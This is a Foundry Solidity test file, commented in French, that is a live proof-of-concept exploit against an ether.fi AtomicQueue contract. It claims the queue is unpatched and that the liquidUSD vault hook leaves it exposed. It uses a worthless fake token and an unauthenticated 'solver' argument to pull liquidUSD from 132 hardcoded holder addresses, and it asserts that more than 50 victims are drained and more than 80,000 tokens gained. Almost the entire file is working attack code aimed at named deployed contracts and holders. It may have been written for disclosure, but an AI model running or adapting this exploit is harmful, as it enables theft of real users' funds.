// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

interface IERC20L {
    function balanceOf(address) external view returns (uint256);
    function allowance(address,address) external view returns (uint256);
    function approve(address,uint256) external returns (bool);
    function decimals() external view returns (uint8);
}
interface IAtomicQueueL {
    struct AtomicRequest { uint64 deadline; uint88 atomicPrice; uint96 offerAmount; bool inSolve; }
    function updateAtomicRequest(IERC20L offer, IERC20L want, AtomicRequest calldata userRequest) external;
    function solve(IERC20L offer, IERC20L want, address[] calldata users, bytes calldata runData, address solver) external;
}

/// @notice mempool token sans valeur
contract FakeOfferL {
    uint8 public constant decimals = 18;
    mapping(address=>uint256) public balanceOf;
    mapping(address=>mapping(address=>uint256)) public allowance;
    constructor(uint256 s){ balanceOf[msg.sender]=s; }
    function approve(address x,uint256 a) external returns(bool){ allowance[msg.sender][x]=a; return true; }
    function transfer(address t,uint256 a) external returns(bool){ balanceOf[msg.sender]-=a; balanceOf[t]+=a; return true; }
    function transferFrom(address f,address t,uint256 a) external returns(bool){
        if(allowance[f][msg.sender]!=type(uint256).max) allowance[f][msg.sender]-=a;
        balanceOf[f]-=a; balanceOf[t]+=a; return true;
    }
}

/// @title PoC LIVE — AtomicQueue.drain via `solver` non authentifié (opérateur non bloqué sur liquidUSD)
/// @notice L'AtomicQueue ether.fi (0xD45884…) n'a jamais été patchée ; le hook du vault liquidUSD
///         (0xdfa4…) ne bloque PAS operator=AtomicQueue (contrairement à liquidETH/liquidBTC).
///         132 holders ont conservation solde + allowance -> 84 266,86 liquidUSD tirables.
contract LiquidUSDPoC is Test {
    IAtomicQueueL constant QUEUE = IAtomicQueueL(0xD45884B592E316eB816199615A95C182F75dea07);
    IERC20L constant LUSD = IERC20L(0x08c6F91e2B681FaF5e17227F2a44C307b3C1364C);

    FakeOfferL offer;

    function setUp() public {
        offer = new FakeOfferL(1000e18);
        offer.approve(address(QUEUE), type(uint256).max);
    }

    function _victims() internal pure returns (address[] memory v) {
        v = new address[](132);
        v[0] = 0xb774E7678F3c341B81a926bd5DD58d97585700FC;
        v[1] = 0x205516c83417B876B4c2b0097a054114f402722F;
        v[2] = 0x95F1aCe764D27f68f38F422E207Cfa306ffb9365;
        v[3] = 0xbDAc05564bB5D299A0aeF8bB81D1f2701364193D;
        v[4] = 0x89906D77767F21E8f759141DB9D98CC38d283F05;
        v[5] = 0xcdFA53cDae342ee9e4dd2fB2A1d2959393B98512;
        v[6] = 0x9BD38a429329F60Cb364E7C55dF0A3659F5eA14c;
        v[7] = 0xF601d1f8e82fC71514E88Bc2B0A26D8A305F9985;
        v[8] = 0x654Abc714E8eCDa0dCa94824331d814BF5299C63;
        v[9] = 0xC2528d0Ac76579A2F2CCc45659E905081A96e45E;
        v[10] = 0x989b3c9F5bC4189dFaEe8EfAC99F9638d39FC45d;
        v[11] = 0x6385f783506A8E4917569dcF017202FfB5Ea3E0E;
        v[12] = 0xB2eeD71e3556aAA0CA805faCd67b629938eB021D;
        v[13] = 0x2e5C0674DA08C3461A12bC4B44DAD48727729497;
        v[14] = 0x5DD596C901987A2b28C38A9C1DfBf86fFFc15d77;
        v[15] = 0x31d3243CfB54B34Fc9C73e1CB1137124bD6B13E1;
        v[16] = 0x14D74dbA5992b2FD70E9AD4b98A01eC59BbE789f;
        v[17] = 0xCBBACCBA67f26811e95CBa810059A3Ea0843FD1F;
        v[18] = 0xc779B9cC7CF7C070Fc779eD8ba17c45151A9894a;
        v[19] = 0xed63B1e1ba7692e9FC5389b0599C5865b2362a8A;
        v[20] = 0xBa148B8B533bD265766Fe513b9c71551Dd19eF25;
        v[21] = 0xBc9294648841Bb94322342846432eD443D150A8F;
        v[22] = 0x6B92786EE964E07E30E5737f482EC905A9cb34Cb;
        v[23] = 0x2EF045D122973E4EA96d02dE3A453EA7897776D0;
        v[24] = 0x3524C0E05F7cd78756CD5225fD91Fca6Ec1E3D72;
        v[25] = 0xC656587fDa2aE42124bc51cbde4C045F994De418;
        v[26] = 0xBe09A9497476014FeBB99b53D6AB42769B5695fd;
        v[27] = 0x65fD98167663dd640431334530231f2A5Ee7c97c;
        v[28] = 0x5501732450026940703A1399d9841c2541c68fE6;
        v[29] = 0x2f89A04e5c93220299271dB68a5cBAc0bc359C9F;
        v[30] = 0x4a32BFe29Bb2acF91209B101bAe2bA51BC675B9c;
        v[31] = 0x818d1b45A6E6bFe6Cd5BB662B76361C3c7Db72A8;
        v[32] = 0xb102bE5f95A70cEE4c2b2c36a5387476e18974Ae;
        v[33] = 0x3c36247f186037DC2085b5d3629e9933141dBD29;
        v[34] = 0xBEe377A1F80f57FCCF64f0Ac86c54a89402AcA05;
        v[35] = 0xc9d8A8Be2d97D1aC45884DD6bA23aC7da82B804A;
        v[36] = 0xa10d5174c3950ddC4a56980e3dd7e6fa4c06a2E5;
        v[37] = 0x25eCb061306AC5A69B9C4E6D81fB6BC59aFd0566;
        v[38] = 0xFF66CEbD44178910E5638D6918510C6D54f55683;
        v[39] = 0x2a05d0D7EEf371B4D85b7acC111908E97c834b3d;
        v[40] = 0x831A8DE57159456372E6Ed5dA57FD92885c6eC1B;
        v[41] = 0x0CCe73a2EEb74043Bf2147Bb151975fb1b6A4320;
        v[42] = 0x1875C0E065b813292627Aa9a675828c9bebEB7f9;
        v[43] = 0x69C2e9A3d7b10B626f5C5BC1a653774BeF908aDc;
        v[44] = 0x27e32Ef9576dc05F4D08d978106fC16351d4cb0c;
        v[45] = 0x92bC7CEd740f280D19EA3B944278EDC320b4a52c;
        v[46] = 0xe6c3FB54054547Ed12205bf5cfc298fFc8188e88;
        v[47] = 0x9080e9Ad688a2Fd54C1e524E80028e2820D68628;
        v[48] = 0x53c26A4E5b698940c3A0c520821544f7a48Ade5b;
        v[49] = 0x0d244801F71cD0b35eb92b060d7dEC86ec827D3C;
        v[50] = 0xD46077210e20E3B23C201360Ac20642e71ca32b3;
        v[51] = 0x2c0205A117caDD1ECb842453710db7755648f633;
        v[52] = 0x46847544430F1f2aD2ADCD014f034baD59c79444;
        v[53] = 0x9Bc54B27D43c0DE1683ce9f9266D6bC22F687c3B;
        v[54] = 0xC21A5ee89D306353e065a6dd5779470DE395DBaC;
        v[55] = 0x5618207d27D78F09f61A5D92190d58c453feB4b7;
        v[56] = 0x948E4a560F0466A27beF190306565cFEF9fc0d7E;
        v[57] = 0x7E48bEBaE78B549369288bA2d7D556586000F0bf;
        v[58] = 0x993E490363E6921AB8bd7f78d26AECBfcba3c505;
        v[59] = 0xfBd10d456b1285ca4465E6f5189f62F02a0020aA;
        v[60] = 0x085Da37496d8622A53057F7519ADdCeA3f73cbd4;
        v[61] = 0xeB537F8F556002935A35fAa58d8003286e8B8236;
        v[62] = 0x5858253A06F04E4Db801cE3822Ba2CC43e79F9EF;
        v[63] = 0x809d093065B04072e67511a94618Eb878fEAEeEC;
        v[64] = 0x4a673a9Cae880592c22e084a70C4a5d6Defd823C;
        v[65] = 0x4E73Eaeea9D155907aC38DD689606C631D361ce8;
        v[66] = 0x8499534d937ECa5A7d5e5326E6d583f1AE01F0f6;
        v[67] = 0xD4897Bf356ED15528CBFDb386228f65EA90a01a3;
        v[68] = 0x7ab9df0E46Ad7d0139c278518E72F66e3aF1596D;
        v[69] = 0xaA862F977d6916A1e89E856FC11Fd99a2F2fAbF8;
        v[70] = 0xbE91b43505eceC7EF8A9B7bB54bd23343d92fCC3;
        v[71] = 0xB454FF5200FB147782af6bEFB9E99031cbb8dC0f;
        v[72] = 0xC77aF5c31217bA644ADAA02A1F81eC4aBFbA3F8D;
        v[73] = 0xB7d75e7b4865447103B4214726AE933D13866F99;
        v[74] = 0x533289c78512954bCE3b66cF947b32CCaa833CD1;
        v[75] = 0x953FEe2b29738a4f9f70AB3fd3552430022e56Bb;
        v[76] = 0xedB5862204105C54a3f1F647DBdCF1C79BCA6D83;
        v[77] = 0x80F849a5e7cb6CF07F1146135BC9c6BfF3F004f8;
        v[78] = 0xE719d8978859A85BEa610831e6A14766C6e7E9b7;
        v[79] = 0xa0b2adD6370116e524490De2C604A570b7cFF723;
        v[80] = 0x450C4CcF897c23136c230d33a1d42C2037815CCC;
        v[81] = 0x63c99Ea3C5fEa27789998EAFdb18b7702B5fcC56;
        v[82] = 0xb964bB31D9A087407484aAfeC74b1D166abEabb1;
        v[83] = 0x8A0481811502f26FFc35104764D5c6B688a52407;
        v[84] = 0x4942CF9B874870612E03340aA65DEe39791603F8;
        v[85] = 0xfc051ACfC544583511333240Ec9f1436D0213C74;
        v[86] = 0xCA63A21562dAE4472bb15351AEe25522e0a14d75;
        v[87] = 0x36C5cab7EdeD34F8aeB2E939B0c15C285FbCcFfa;
        v[88] = 0xbedf98B8F2200a33D9ea8B11b579dbEAE137AB66;
        v[89] = 0xb51a6B885040B5e45C22FBC3DB0804DD8727bed9;
        v[90] = 0x87A6B386E68B31EE3D52e483145cCf46fa31729A;
        v[91] = 0xADc53Ec5Ceb0C35c663c095dA0Ba7d7ac096BFB3;
        v[92] = 0xd0d05FFbF2051f3e0D7319630cDECba348bBFCFE;
        v[93] = 0x4227d68d94133750CcbA2B35c4cF728f4aedE98f;
        v[94] = 0x3a77Fa7e100D137683eC37821fcC6C46f5FCFBE9;
        v[95] = 0xa3855Ba2236aB8e046F30fca2e525f02E6Af0028;
        v[96] = 0xEB99686333Eb388946a8ac8964EaDcF174C846Ab;
        v[97] = 0xd3F9bdF051CBaC21EB267e6542a47374bE4DDcAa;
        v[98] = 0xDe0f4384e9e171FCbc39A522AffCD2b998DeE186;
        v[99] = 0x2852613A7b33836199bd82984eCb58529306ea81;
        v[100] = 0x2F2e1010cdcc9E28393ABa91E4315a4f18006E15;
        v[101] = 0x154001A2F9f816389b2F6D9E07563cE0359D813D;
        v[102] = 0xAF4C2CF797Aa9519682cEEFd221E3098B098d0a2;
        v[103] = 0x9dbb915f5C428E4076ceF53C75E7aD514Cf301Fd;
        v[104] = 0x68DfDfBAD28601A4b85752ffDb3cc672E4F7A2cD;
        v[105] = 0x810792ba1ffdA4D3c479DE531707Ac56f4Fe8ed1;
        v[106] = 0x5EDb3A936ac2560d5cFCDFFd162919C6D9Bec70A;
        v[107] = 0x594aECbb2094c28f7B02DFC51D93E6aCC565c7c6;
        v[108] = 0xc6165A271f5cB5960c4554a8b44fCf3C75fa7F6C;
        v[109] = 0xA1395D84B9b9F14828bf25Cd0128Eaae0ADaAc62;
        v[110] = 0x8B13f301bcf69Cb40E64f380A1200Ae81d5Ea8a8;
        v[111] = 0x90386E8D8E113984005198b0f2D5fD503A19341B;
        v[112] = 0xD4d855df6a897082a1f85D6bED948DFb0C1ceF14;
        v[113] = 0xAB1D9F9b98a63063b9B4CEA95eFe36958cF999D4;
        v[114] = 0x546BD25e329C7ef69F9Fa4A1b549C3388FD8dDc5;
        v[115] = 0x1275A530e37cEE3fBE64Ad7dd6C288DA6b7a318A;
        v[116] = 0x6D516CE73aE005FaD8AD6A85cCA6FB5C93c8C080;
        v[117] = 0x5fA5d55f11BA187d4C318b21A2c1B67714b5A9e4;
        v[118] = 0x6891f8AdAE83827b67F0387144D4BD4476c94e7C;
        v[119] = 0x8964c4D5274Daf5Ee134e60ed1326677890B4b80;
        v[120] = 0xc1f20cc0fF58560D034931d0bd58F88c30818714;
        v[121] = 0xb0E2AB4f7BCd69464cbC07d615e24cE09308684F;
        v[122] = 0xb4e352E8Af50861AB8B903dEd3307c4B1322aeDb;
        v[123] = 0x2B514F971ABc4A771Fdb77c83be9a9e07716E531;
        v[124] = 0x6Cb43CDC8B1f120568c9c7849E1D59644dDa45BD;
        v[125] = 0x2461C9b925C99faC131a129BB25A3733e295dc0c;
        v[126] = 0x666E25c77230983CC27DE91CA57825798354086B;
        v[127] = 0x7F846706345a0D89b5B87DB02978A318648CE12E;
        v[128] = 0x4124FCe7366a53E0e12a8810fDE1fB1cc57a0B69;
        v[129] = 0x43048B8F0b877cb24ab12263095D8B5b7aA0eDB7;
        v[130] = 0x5af5bC81a11A1B28b0960752Ea4D86C5Ac34f245;
        v[131] = 0x67eac048648189b2CdCaF82A51f7adA36aD20621;
    }

    function testLiveDrainLiquidUSD() public {
        address[] memory victims = _victims();
        uint256 exploited;
        uint256 expected;
        for (uint256 i; i < victims.length; ++i) {
            address v = victims[i];
            uint256 pullable = _min(LUSD.balanceOf(v), LUSD.allowance(v, address(QUEUE)));
            if (pullable == 0) continue;
            if (pullable > type(uint88).max) pullable = type(uint88).max;
            IAtomicQueueL.AtomicRequest memory req = IAtomicQueueL.AtomicRequest({
                deadline: type(uint64).max,
                atomicPrice: uint88(pullable),
                offerAmount: 1e18,
                inSolve: false
            });
            QUEUE.updateAtomicRequest(IERC20L(address(offer)), LUSD, req);
            address[] memory users = new address[](1);
            users[0] = address(this);
            try QUEUE.solve(IERC20L(address(offer)), LUSD, users, "", v) {
                exploited++;
                expected += pullable;
            } catch {
                // victime dont le callback finishSolve revert -> ignoree
            }
        }
        uint256 gained = LUSD.balanceOf(address(this)); // 6 decimals
        emit log_named_uint("victimes drainees", exploited);
        emit log_named_decimal_uint("liquidUSD gagne", gained, 6);
        emit log_named_decimal_uint("attendu (somme pullable)", expected, 6);
        assertGt(exploited, 50, "plus de 50 victimes attendues");
        assertGt(gained, 80000e6, "plus de 80 000 liquidUSD attendus");
        assertEq(gained, expected, "gain == somme des pullable");
    }

    function _min(uint256 a, uint256 b) internal pure returns (uint256) { return a < b ? a : b; }
}
